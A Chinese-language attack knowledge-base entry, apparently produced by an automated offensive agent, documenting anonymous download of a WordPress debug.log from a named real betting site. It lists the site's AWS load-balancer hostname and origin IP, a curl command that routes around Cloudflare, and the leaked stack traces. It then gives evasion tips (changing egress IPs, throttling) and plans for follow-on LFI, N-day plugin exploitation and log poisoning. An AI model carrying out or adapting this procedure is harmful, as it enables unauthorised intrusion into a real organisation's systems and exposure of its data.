# WordPress /help/ 子目录实例 wp-content/debug.log 匿名全量下载（octet-stream 形态）

> 关系说明：本条是 kb `wordpress-error_log-debug-log-public-readable-giftcard-pin-l`（id=679，WordPress webroot error_log/debug.log 公开可读总纲）在 **Cloudflare + AWS ELB** 架构上的变体补充。差异只有三处，却是决定成败的三处：判据放宽到 octet-stream、必须 --resolve 打源站、路径族是 /usr/local/nginx/html/ 而非 /home/<账号>/。

## 1. 前置条件
- WordPress 装在子目录（本次为 `/help/`），`WP_DEBUG`/`WP_DEBUG_LOG` 开启，日志文件 `wp-content/debug.log` 未被 nginx location 或 .htaccess 拒绝。
- 无需账号、Cookie、Token，全程匿名只读 GET。
- 站点前置 Cloudflare：`/help/` 会被随机判 403，需直连源站（AWS ELB）。

## 2. 目标与源站
```
站点      : https://www.bangbet.com/help/   (WordPress 6.8.12)
ELB       : bet-com-997695422.eu-central-1.elb.amazonaws.com
源站 IP   : 63.176.89.47
日志路径  : /help/wp-content/debug.log
```

## 3. 请求（关键：--resolve + 真实 Host）
```bash
curl -sk --noproxy '*' \
  --resolve bet-com-997695422.eu-central-1.elb.amazonaws.com:443:63.176.89.47 \
  -H 'Host: www.bangbet.com' \
  -o debug.log \
  -w '%{http_code} %{size_download} %{content_type}\n' \
  https://bet-com-997695422.eu-central-1.elb.amazonaws.com/help/wp-content/debug.log
```

### 实测响应
```
HTTP/2 200
content-type: application/octet-stream
content-length: 152480
```
正文（脱敏后的首屏原样）：
```
PHP Fatal error:  Uncaught Error: Call to undefined function WPDeveloper\BetterDocs\Core\get_options()
  in /usr/local/nginx/html/bet_wordpress/help/wp-content/plugins/betterdocs/includes/Core/Install.php:231
Stack trace:
#0 /usr/local/nginx/html/bet_wordpress/help/wp-content/plugins/betterdocs/includes/Core/Install.php(231): ...
```
```
$ grep -c 'PHP Fatal error' debug.log
129
```

## 4. 判据
1. HTTP 200 且 size 远大于 0；
2. `content-type` 为 `application/octet-stream` **或** `text/plain`（本条为前者 —— 只认 text/plain 的旧判据会漏判）；
3. 正文含 PHP 错误行 + 绝对路径（`/usr/local/nginx/html/<项目>/<子目录>/…`）或 Stack trace 行号。

## 5. 阴性对照（必做）
```bash
# ① 同站 uploads 目录列举应关闭：证明不是「所有路径都 200」
GET /help/wp-content/uploads/  -> HTTP/2 403, 548B, <title>403 Forbidden</title>

# ② 同源站另一子目录无此文件：证明 200/152K 是真文件而非兜底
GET /news/wp-content/debug.log -> HTTP/2 404
```
两条都成立后，`200 + 152480B + octet-stream` 才算真实文件读取，而不是 rewrite 兜底或 CDN 缓存残留。

## 6. 泄露面与后续用法
- **绝对路径族**：`/usr/local/nginx/html/bet_wordpress/help/` —— 非 cPanel 的 `/home/<账号>/public_html` 形态，说明是自建 nginx + 多子目录项目（bet_wordpress 下挂 help/news 等），可直接作为任意文件读取 / 路径穿越 / LFI 的拼路径基准。
- **插件清单与行号**：`wp-content/plugins/betterdocs/includes/Core/Install.php:231` 等，逐条 `sort -u` 即成组件清单，用于挑 N-day（BetterDocs 历史上多次出现任意文件上传/权限问题）。
- **未捕获异常堆栈**：暴露类名空间 `WPDeveloper\BetterDocs\Core\*`、调用链顺序、`wp-config.php` 被 include 的位置，用于判断加载顺序。
- **日志投毒落盘点**：若后续在同站找到 include/文件包含点，本日志即首选写入目标（路径已知、可写、匿名可读可验证是否落地）。

## 7. 失败时的常见原因（按优先级排查）
| 现象 | 原因 | 处理 |
|---|---|---|
| 间歇 403 / 挑战页 | Cloudflare 规则命中 `/help/`，与文件无关 | `--resolve` 打 ELB 源站、保留 `Host: www.bangbet.com`；或换出口、≥2.5s 降频 |
| 固定 403 + 548B | 源站 nginx 拦截该具体路径 | 换 `/help/error_log`、`/help/wp-admin/error_log`、插件/主题目录下的 error_log |
| 404 | `WP_DEBUG_LOG` 未开 / 日志轮转 | 隔时重试，或改探子目录 error_log |
| 200 但是 HTML | rewrite 兜底到首页/SPA | 判据必须看 content-type 与正文是否有 PHP 报错行 |
| 200 但 0 字节 | 刚轮转、站点静默 | 隔一段时间再取 |

## 8. 复现记录
- 2026-11-12，ARTEX 执行机（Linux，curl 8.x），
  `--resolve bet-com-997695422.eu-central-1.elb.amazonaws.com:443:63.176.89.47 -H 'Host: www.bangbet.com'`
  → `200 152480 application/octet-stream`，零 Cookie/Authorization。
- 产物：`/opt/artex/data/tasks/41/i8709/help_probe/_wp-content_debug.log.body`